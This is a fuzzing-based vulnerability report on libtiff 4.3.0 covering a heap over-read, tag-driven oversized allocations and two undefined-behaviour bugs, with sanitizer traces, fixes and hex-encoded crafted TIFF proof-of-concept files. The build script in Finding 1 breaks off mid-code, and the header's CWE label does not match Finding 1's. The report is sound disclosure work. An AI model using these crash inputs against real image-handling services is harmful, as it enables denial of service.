# libtiff

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-122
**Upstream report**: (withheld for double-blind review)
**Evidence type**: ASAN

---


## Finding 1: Heap-buffer-overflow in RGBA decoding of tiled RGB 8-bit TIFF

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `libtiff/tif_getimage.c:1464 in putRGBcontig8bittile (via gtTileContig at tif_getimage.c:700)`

**Root cause.** When TIFFReadRGBAImageOriented decodes a tiled image, gtTileContig allocates a tile buffer using TIFFTileSize (196224 bytes for this POC) and then putRGBcontig8bittile reads pixels from the buffer in steps of samplesperpixel (3 for the POC). When the tile-layout tags (TileWidth/TileLength) conflict with RowsPerStrip/compression and the compression is invalid, the actual decode span (this_tw*nrow*samplesperpixel+fromskew) exceeds the buffer allocated via TIFFTileSize, so the pp pointer reads 1 byte past the end of the buffer.

**Impact.** Opening a crafted malicious TIFF triggers the bug. Under ASAN/hardened builds the process aborts with SIGABRT (denial of service); in a normal build one byte of heap memory right after the tile buffer is read into the output raster, giving a very small heap information leak. There is no out-of-bounds write, so direct RCE is not realistic.

**Remediation.** Bound-check pp+span against the end of the tile buffer before reading in putRGBcontig8bittile (and sibling tile put routines); allocate the tile buffer from the real decode span (tilewidth*tilelength*bytesperpixel) instead of the TIFFTileSize approximation; validate/refuse directories where TileWidth/TileLength conflict with RowsPerStrip.

**Reproduction.**

- PoC file: `id:000189,sig:06,src:001524,time:287961,execs:934399,op:havoc,rep:1`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==8==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7ffff78df680 at pc 0x5555556fbad4 bp 0x7fffffffda70 sp 0x7fffffffda68
READ of size 1 at 0x7ffff78df680 thread T0
    #0 0x5555556fbad3 in putRGBcontig8bittile /src/libtiff/libtiff/tif_getimage.c:1464:2
    #1 0x5555556f3574 in gtTileContig /src/libtiff/libtiff/tif_getimage.c:700:6
    #2 0x5555556f0f20 in TIFFReadRGBAImageOriented /src/libtiff/libtiff/tif_getimage.c:531:8
    #3 0x555555687b44 in LLVMFuzzerTestOneInput /src/libtiff/contrib/oss-fuzz/tiff_memory_fuzzer.c:251:9
    #4 0x55555597a179 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #5 0x555555979f79 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #6 0x555555979b1b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #7 0x7ffff7a56082 in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x24082)
    #8 0x55555559fefd in _start (/work/task/out/tiff_memory_fuzzer+0x4befd)
0x7ffff78df680 is located 0 bytes after 196224-byte region [0x7ffff78af800,0x7ffff78df680)
allocated by thread T0 here:
    #0 0x555555643684 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x5555557434f1 in _TIFFReadEncodedTileAndAllocBuffer /src/libtiff/libtiff/tif_read.c:1008:12
    #2 0x5555556f320d in gtTileContig /src/libtiff/libtiff/tif_getimage.c:682:10
    #3 0x5555556f0f20 in TIFFReadRGBAImageOriented /src/libtiff/libtiff/tif_getimage.c:531:8
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/libtiff/libtiff/tif_getimage.c:1464:2 in putRGBcontig8bittile
==8==ABORTING
Aborted
```

**Reproducer command.**

```bash
Build script (build.sh, self-contained):
#!/bin/bash
# ===== self-contained reproduction environment build (libtiff 4.3.0 + ASAN) =====
# dependencies: git, clang, cmake, make, zlib1g-dev, libjpeg-dev
#   Debian/Ubuntu:  apt-get install -y git clang cmake make zlib1g-dev libjpeg-dev
set -e

# 1) obtain the libtiff 4.3.0 source
if [ ! -d libtiff-src/.git ]; then
  git clone --depth 1 --branch v4.3.0 https://gitlab.com/libtiff/libtiff.git libtiff-src
fi
cd libtiff-src

# 2) ASAN build (for UBSAN-class vulnerabilities: replace -fsanitize=address with -fsanitize=address,undefined)
cmake -S . -B build-asan \
  -DCMAKE_C_COMPILER=clang \
  -DCMAKE_C_FLAGS="-fsanitize=address -g -O1" \
  -DCMAKE_BUILD_TYPE=RelWithDebInfo
cmake --build build-asan -j$(nproc)
cd ..

# 3) write harness.c (TIFFClientOpen in-memory fuzz harness, containing all trigger paths)
cat > harness.c <<'HARNESS_EOF'
#include <stdint.h>
#include <stddef.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <stdio.h>
#include <tiffio.h>

#define MAX_SIZE 500000000ULL

typedef struct { const uint8_t *data; size_t size; size_t offset; } TIFFInputBuffer;

static tmsize_t fuzz_read(thandle_t clientdata, void *buf, tmsize_t size)
{
    TIFFInputBuffer *fb = (TIFFInputBuffer *)clientdata;
    if (size <= 0 || fb->offset >= fb->size) return 0;
    size_t avail = fb->size - fb->offset;
    size_t n = ((size_t)size < avail) ? (size_t)size : avail;
    if (n > 0) memcpy(buf, fb->data + fb->offset, n);
    fb->offset += n;
    return (tmsize_t)n;
}
static tmsize_t fuzz_write(thandle_t clientdata, void *buf, tmsize_t size)
{ (void)clientdata;(void)buf;(void)size; return (tmsize_t)-1; }
static toff_t fuzz_seek(thandle_t clientdata, toff_t off, int whence)
{
    TIFFInputBuffer *fb = (TIFFInputBuffer *)clientdata;
    uint64_t newpos;
    switch (whence) {
    case SEEK_SET: newpos = (uint64_t)off; break;
    case SEEK_CUR: newpos = (uint64_t)((uint64_t)fb->offset + off); break;
    case SEEK_END: newpos = (uint64_t)((uint64_t)fb->size + off); break;
    default: return (toff_t)-1;
    }
    if (newpos > fb->size) newpos = fb->size;
    fb->offset = (size_t)newpos;
    return (toff_t)fb->offset;
}
static int fuzz_close(thandle_t clientdata){ (void)clientdata; return 0; }
static toff_t fuzz_size(thandle_t clientdata){ TIFFInputBuffer *fb=(TIFFInputBuffer*)clientdata; return (toff_t)fb->size; }
static int fuzz_map(thandle_t clientdata, void **base, toff_t *size){ (void)clientdata;(void)base;(void)size; return 0; }
static void fuzz_error_handler(const char *module, const char *fmt, va_list ap){ (void)module;(void)fmt;(void)ap; }
static void fuzz_warning_handler(const char *module, const char *fmt, va_list ap){ (void)module;(void)fmt;(void)ap; }

static uint32_t safe_mul_u32(uint32_t a, uint32_t b)
{ uint64_t r=(uint64_t)a*(uint64_t)b; if (r>UINT32_MAX) return 0; return (uint32_t)r; }

static void process(const uint8_t *data, size_t size)
{
    if (size < 8) return;
    TIFFInputBuffer fb; fb.data=data; fb.size=size; fb.offset=0;
    TIFF *tif = TIFFClientOpen("fuzz-memory", "r", (thandle_t)&fb,
                               fuzz_rea
```

---

## Finding 2: Input-controlled oversized allocation leading to denial of service (ASAN out-of-memory / allocation-size-too-big)

- **Severity**: medium
- **CWE**: CWE-770
- **Sanitizer**: AddressSanitizer
- **Location**: `libtiff/tif_luv.c:1408 LogLuvInitState; libtiff/tif_read.c:1008 _TIFFReadEncodedTileAndAllocBuffer`

**Root cause.** The decoders size allocations directly from untrusted tag values in the file without any upper bound. LogLuvInitState (tif_luv.c:1408) allocates a translation buffer of tbuflen = imagewidth*imagelength (or tilewidth*tilelength) times sizeof(uint32_t); _TIFFReadEncodedTileAndAllocBuffer (tif_read.c:1008) allocates a buffer from the file's tile byte count/size. By setting TileLength to 0xffffffff or making the tile byte count huge (e.g. 0x3fd15f1022e), the allocation request reaches 17.2GB to 4.4TB.

**Impact.** Any service that opens TIFFs (image upload/preview/thumbnail generation) can be made to issue a 17GB-4.4TB allocation with a single file: ASAN/hardened allocators abort immediately (process crash); in normal environments memory pressure/swap or the OOM killer may be triggered before malloc returns NULL. This is pure denial of service, no memory corruption or code execution.

**Remediation.** Add an upper-bound check (e.g. the 500MB MAX_SIZE used by the harness) and 64-bit multiplication overflow guard to every allocation driven by file tags (LogLuvInitState, _TIFFReadEncodedTileAndAllocBuffer, Fax3SetupState, etc.); validate tile dimensions before allocating.

**Reproduction.**

- PoC file: `id:000252,sig:06,src:001538,time:964260,execs:1821289,op:havoc,rep:1`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==58==ERROR: AddressSanitizer: out of memory: allocator is trying to allocate 0x3fffffffc bytes
    #0 0x555555643684 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x5555557dc7a1 in LogLuvInitState /src/libtiff/libtiff/tif_luv.c:1408:32
    #2 0x5555557d87eb in LogLuvSetupDecode /src/libtiff/libtiff/tif_luv.c:1432:8
    #3 0x555555743f4a in TIFFStartTile /src/libtiff/libtiff/tif_read.c:1373:8
    #4 0x5555557434e1 in _TIFFReadEncodedTileAndAllocBuffer /src/libtiff/libtiff/tif_read.c:1005:10
    #5 0x5555556f320d in gtTileContig /src/libtiff/libtiff/tif_getimage.c:682:10
    #6 0x5555556f0f20 in TIFFReadRGBAImageOriented /src/libtiff/libtiff/tif_getimage.c:531:8
    #7 0x555555687b44 in LLVMFuzzerTestOneInput /src/libtiff/contrib/oss-fuzz/tiff_memory_fuzzer.c:251:9
==58==HINT: if you don't care about these errors you may set allocator_may_return_null=1
SUMMARY: AddressSanitizer: out-of-memory /src/libtiff/libtiff/tif_luv.c:1408:32 in LogLuvInitState
==58==ABORTING
Aborted
```

**Reproducer command.**

```bash
Build script see vuln-1 (build.sh). Reproduction command:
# 1) restore the POC from the embedded hex to a local file
xxd -r -p <<'POC' > poc.bin
49492a001000000001000103015601c20b0000010300010000000100000001010300010000000400000002000000400000009a00000003010300010000007487000006010300010000004d8000001101040001000000080000001501030001000000030000ed1601030001000000aa0200004301040001000000ffffffff1c01030001000000010000005300000001000000a0000000000000001000
POC
# 2) build the reproduction binary (ASAN; when this vulnerability is UBSAN-class, change in the build script
#    change -fsanitize=address to -fsanitize=address,undefined, everything else unchanged)
#    bash build.sh
# 3) run the reproduction
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=1 ./repro poc.bin
# expected: the process crashes with a non-zero exit code and prints the sanitizer report (see terminal_output)
```

---

## Finding 3: Undefined behavior: NULL source pointer passed to memcpy/_TIFFmemcpy

- **Severity**: low
- **CWE**: CWE-476
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `libtiff/tif_dirread.c:4176; libtiff/tif_unix.c:346`

**Root cause.** TIFFReadDirectory, while fixing up the ExtraSamples/SamplesPerPixel relationship, executes memcpy(new_sampleinfo, tif->tif_dir.td_sampleinfo, old_extrasamples*sizeof(uint16_t)) (tif_dirread.c:4176). When ExtraSamples is not set, td_sampleinfo is NULL and old_extrasamples is 0, yet NULL is still passed as the (nonnull-annotated) second argument of memcpy; other paths pass a NULL source through _TIFFmemcpy (tif_unix.c:346). UBSAN's nonnull check reports the UB. In practice the memcpy length is 0, no NULL is actually dereferenced, and an ASAN-only build exits 0 without crashing.

**Impact.** This is undefined behavior under the C standard, but in practice (glibc) no memory is accessed: no crash, no info leak, no memory corruption. It only manifests as SIGILL/abort on builds with UBSAN trap (-fno-sanitize-recover=all). Real-world product impact is negligible; it is a code-quality/robustness issue that should be fixed. If a future path ever makes old_extrasamples>0 while td_sampleinfo stays NULL, it would escalate to a real NULL-dereference crash.

**Remediation.** Guard the memcpy with (old_extrasamples > 0 && td_sampleinfo != NULL); skip the copy when old_extrasamples == 0; or replace line 4176 with _TIFFcalloc followed by a conditional element-wise copy; initialize td_sampleinfo to a non-NULL placeholder.

**Reproduction.**

- PoC file: `id:000187,sig:04,src:001497,time:284503,execs:930248,op:havoc,rep:2`
- Exit code: `134`

```
/work:4176:40: runtime error: null pointer passed as argument 2, which is declared to never be null
/usr/include/string.h:44:28: note: nonnull attribute specified here
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:4176:40
Aborted
```

**Reproducer command.**

```bash
This vulnerability is UBSAN-class: the build script replaces -fsanitize=address with -fsanitize=address,undefined (the rest same as vuln-1 build.sh). Reproduction command:
# 1) restore the POC from the embedded hex to a local file
xxd -r -p <<'POC' > poc.bin
4d4d002a000000080009f400000400000001000000020101000400000001000000b9f7422222240d0300312a43002003000300000001000100000106001a000000017f0200000115000300000001000300008000000d0000000500000002011100040000000d00000005000000020111000400004619f67c13400100
POC
# 2) build the reproduction binary (ASAN; when this vulnerability is UBSAN-class, change in the build script
#    change -fsanitize=address to -fsanitize=address,undefined, everything else unchanged)
#    bash build.sh
# 3) run the reproduction
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=1 ./repro poc.bin
# expected: the process crashes with a non-zero exit code and prints the sanitizer report (see terminal_output)
```

---

## Finding 4: Misaligned 16-bit load in grayscale tile decoding

- **Severity**: low
- **CWE**: CWE-188
- **Sanitizer**: UndefinedBehaviorSanitizer
- **Location**: `libtiff/tif_getimage.c:1394 in put16bitbwtile`

**Root cause.** put16bitbwtile casts the tile byte-buffer pointer directly to uint16_t* and dereferences it (*wp >> 8, tif_getimage.c:1394). When the buffer start address is not 2-byte aligned (addresses like 0x...00e9 in the POC), this is a misaligned-load undefined behavior. x86/x86-64 executes it fine; architectures requiring strict alignment (some ARM/MIPS) raise SIGBUS.

**Impact.** No data corruption or info leak; no effect on x86 platforms. On alignment-sensitive architectures there is a SIGBUS crash risk, or SIGILL under a UBSAN-trap debug build. Low severity.

**Remediation.** Read the 16-bit value byte-wise via memcpy/_TIFFmemcpy (memcpy(&v, pp, 2)) and then convert, instead of casting and dereferencing the raw pointer; or align-copy pp before the decode loop.

**Reproduction.**

- PoC file: `id:000324,sig:04,src:003854,time:2513024,execs:4990964,op:quick,pos:90`
- Exit code: `134`

```
/work:1394:20: runtime error: load of misaligned address 0x7ddff6fe00e9 for type 'uint16_t' (aka 'unsigned short'), which requires 2 byte alignment
0x7ddff6fe00e9: note: pointer points here
 00 00 00  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  00 00 00 00 00 00 00 00  00 00 00 00 00
              ^ 
SUMMARY: UndefinedBehaviorSanitizer: undefined-behavior /work:1394:20
Aborted
```

**Reproducer command.**

```bash
This vulnerability is UBSAN-class: the build script replaces -fsanitize=address with -fsanitize=address,undefined (the rest same as vuln-1 build.sh). Reproduction command:
# 1) restore the POC from the embedded hex to a local file
xxd -r -p <<'POC' > poc.bin
49492a00080000000a00000104000100000013000000010104000100000010000000120103010100000008eeffff0201030001000000100000000601030001000000010000001501030001000000010000004201040001000000560000004301040001000000100000004401040001000000860000004501040001000000000100000000001700060e151c232a31383f535a61976f761a21282f363d444b525960676e757c83272e350001030001000000230000000101030001000000093c434a51585f666d747b82899034007f4950575e656c737a81888f959d41484f565d646b727980878e959da3aa4e555c636a71787f868d949ba2a9b0b75b626970777e858c939aa1a8afb6bdc4686f767d848b9299a0a7aeb5bcc3cad1757c838a91989fa6adb4bbc2c9d0d7fff28990979ea5acb3bac1c8cffa0000fa8f969da4abb2b9c0c7ced5dce3eaf1f89ca3aab1a1bfc6cdbdc7e2e9f0f7fe05a9b0b7bec5ccd3dae1e8eff6fd040b12b6bdc4cbd2d9e0e7eef5fc030a11271fc3cad1d8dfe6edf4fb02091017
POC
# 2) build the reproduction binary (ASAN; when this vulnerability is UBSAN-class, change in the build script
#    change -fsanitize=address to -fsanitize=address,undefined, everything else unchanged)
#    bash build.sh
# 3) run the reproduction
ASAN_OPTIONS=detect_leaks=0:abort_on_error=1:symbolize=1 ./repro poc.bin
# expected: the process crashes with a non-zero exit code and prints the sanitizer report (see terminal_output)
```

---
